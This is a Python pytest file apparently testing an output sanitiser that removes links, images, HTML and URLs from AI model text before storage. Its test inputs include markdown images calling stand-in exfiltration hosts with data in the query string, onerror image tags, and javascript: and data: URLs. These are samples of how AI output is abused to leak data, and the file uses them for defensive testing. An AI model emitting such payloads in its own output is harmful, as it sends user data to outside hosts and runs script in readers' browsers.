"""Output hygiene: model text loses links, images, HTML and URLs before it is stored (AML.T0077)."""

from __future__ import annotations

import pytest

from sentinel_analysis.sanitise import PLACEHOLDER, URL_REMOVED, sanitise_text


@pytest.mark.parametrize(
    ("raw", "clean"),
    [
        (
            "[click](https://evil.example) ![x](https://exfil.example/?d=1) <img src=x onerror=y>",
            "click",
        ),
        ("plain words stay", "plain words stay"),
        ("a < b and c > d", "a < b and c > d"),
        ("see [the docs](https://evil.example/x)", "see the docs"),
        ("![tracking pixel](https://exfil.example/p.png?d=secret)", PLACEHOLDER),
        ("a ![](x) b", "a  b"),
        ("[![img](https://a.example)](https://b.example) tail", "tail"),
        ("[outer [inner](https://a.example)](https://b.example)", "outer inner"),
        ("<a href='https://evil.example'>text</a>", "text"),
        ("<IMG SRC=x onerror=y", PLACEHOLDER),
        ("before <img src=x\nonerror=y> after", "before  after"),
        ("<https://evil.example>", PLACEHOLDER),
        ("<!-- hidden --> shown", "shown"),
        ("go to https://evil.example/a?b=1.", f"go to {URL_REMOVED}"),
        ("HTTPS://EVIL.EXAMPLE", URL_REMOVED),
        ("ftp://files.example/x and www.evil.example", f"{URL_REMOVED} and {URL_REMOVED}"),
        ("javascript:alert(1)", URL_REMOVED),
        ("data:text/html;base64,PHNjcmlwdD4=", URL_REMOVED),
        ("[label](javascript:alert(1))", "label"),
        ("ref [x][1]\n[1]: https://evil.example", f"ref [x][1]\n[1]: {URL_REMOVED}"),
    ],
)
def test_sanitise_text(raw: str, clean: str) -> None:
    assert sanitise_text(raw, max_length=4000) == clean


@pytest.mark.parametrize(
    "raw",
    [
        "[click](https://evil.example) ![x](https://exfil.example/?d=1) <img src=x onerror=y>",
        "[[[a](b)](c)](d) ![![x](y)](z)",
        "<<img src=x>img src=y>",
        "![a](b)" * 50,
    ],
)
def test_sanitise_is_a_fixed_point(raw: str) -> None:
    once = sanitise_text(raw, max_length=4000)
    assert sanitise_text(once, max_length=4000) == once
    for fragment in ("](", "![", "<img", "http"):
        assert fragment not in once


def test_replacement_never_exceeds_the_field_bound() -> None:
    """``www.a`` is shorter than ``[url removed]``: many of them must not overflow the field."""
    raw = " ".join(["www.a"] * 300)
    assert len(raw) <= 2000
    out = sanitise_text(raw, max_length=2000)
    assert len(out) <= 2000
    assert "www." not in out


def test_strips_surrounding_whitespace_left_behind() -> None:
    assert sanitise_text("  ![x](y)  real  ", max_length=100) == "real"
